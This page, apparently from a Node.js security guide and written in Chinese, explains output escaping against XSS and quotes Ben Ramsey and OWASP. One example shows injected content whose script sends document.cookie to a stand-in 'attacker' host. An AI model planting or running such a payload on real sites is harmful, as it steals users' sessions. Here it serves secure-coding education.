# 转义输出

### 一段话解释

HTML 和其他 Web 语言将内容与可执行代码混合在一起——单个 HTML 段落中可能同时包含数据的视觉展示和 JavaScript 执行指令。在渲染 HTML 或从 API 返回数据时，我们以为的纯内容实际上可能嵌入了会被浏览器解析并执行的 JavaScript 代码。例如，当我们在页面上渲染攻击者插入数据库的内容（比如 `<div><script>//malicious code</script></div>`）时，就会发生这种情况。要缓解这一风险，可以指示浏览器将任何不可信的数据块仅视为内容，而绝不将其作为代码解析——这种技术称为转义（Escaping）。许多 npm 库和 HTML 模板引擎都提供了转义功能（例如 [escape-html](https://github.com/component/escape-html)、[node-esapi](https://github.com/ESAPI/node-esapi)）。不仅 HTML 内容需要转义，CSS 和 JavaScript 同样需要。


### 代码示例——不要将不可信数据放入 HTML

```html
<script>...NEVER PUT UNTRUSTED DATA HERE...</script>   directly in a script
 
 <!--...NEVER PUT UNTRUSTED DATA HERE...-->             inside an HTML comment
 
 <div ...NEVER PUT UNTRUSTED DATA HERE...=test />       in an attribute name
 
 <NEVER PUT UNTRUSTED DATA HERE... href="/test" />   in a tag name
 
 <style>...NEVER PUT UNTRUSTED DATA HERE...</style>   directly in CSS

```

### 代码示例——可能注入到数据库中的恶意内容

```html
<div>
  <b>A pseudo comment to the a post</b>
  <script>
    window.location='http://attacker/?cookie='+document.cookie
</script>
</div>

```

<br/><br/>

### 博客摘录：“当我们不希望字符被解析时”

摘自博客 [benramsey.com](https://benramsey.com/articles/escape-output/)
> 数据可能会以各种形式从你的应用中输出：发送到 Web 浏览器的 HTML、发送到数据库的 SQL、发送到 RSS 阅读器的 XML、发送到无线设备的 WML 等等，可能性数不胜数。每一种形式都有自己的一组特殊字符，它们的解析方式与其余普通文本不同。有时我们希望发送这些特殊字符并让它们被解析（例如发送到 Web 浏览器的 HTML 标签）；而在另一些时候（例如来自用户或其他来源的输入），我们不希望这些字符被解析，因此需要对它们进行转义。
>
> 转义有时也称为编码（Encoding）。简而言之，它是一种以不会被执行或解析的方式来表示数据的过程。例如，HTML 会在 Web 浏览器中将以下文本渲染为粗体，因为 `<strong>` 标签具有特殊含义：
>
> ```html
> <strong>This is bold text.</strong>
> ```
>
> 但是，假设我希望直接在浏览器中显示出标签本身，并避免它们被解析。那么，我就需要转义在 HTML 中具有特殊含义的尖括号。下面展示了转义后的 HTML：
>
> ```html
> &lt;strong&gt;This is bold text.&lt;/strong&gt;
> ```

<br/><br/>

### 博客摘录：“OWASP 建议使用专注于安全的编码库”

摘自 OWASP 博客 [XSS（跨站脚本）防护速查表](https://www.owasp.org/index.php/XSS_(Cross_Site_Scripting)_Prevention_Cheat_Sheet)
> “编写这些编码器并不算特别困难，但其中存在不少隐藏的陷阱。例如，你可能会想在 JavaScript 中使用诸如 `\"` 之类的快捷转义方式。然而，这些值非常危险，可能会被浏览器中的嵌套解析器误解。你也可能会忘记转义转义符本身，而攻击者恰恰可以利用这一点来绕过你的安全防护。**OWASP 建议使用专注于安全的编码库，以确保这些规则得到正确实现**。”


<br/><br/>

### 博客摘录：“你必须针对 HTML 的相应位置使用对应的转义语法”

摘自 OWASP 博客 [XSS（跨站脚本）防护速查表](https://www.owasp.org/index.php/XSS_(Cross_Site_Scripting)_Prevention_Cheat_Sheet)
> “但是，如果你将不可信数据放在 `<script>` 标签内的任意位置、诸如 `onmouseover` 的事件处理属性中、CSS 内部或 URL 中，那么 HTML 实体编码就不起作用了。因此，即使你在所有地方都使用了 HTML 实体编码方法，你仍然极有可能面临 XSS 漏洞。你必须针对不可信数据所处的 HTML 文档具体位置，使用相应的转义语法。”
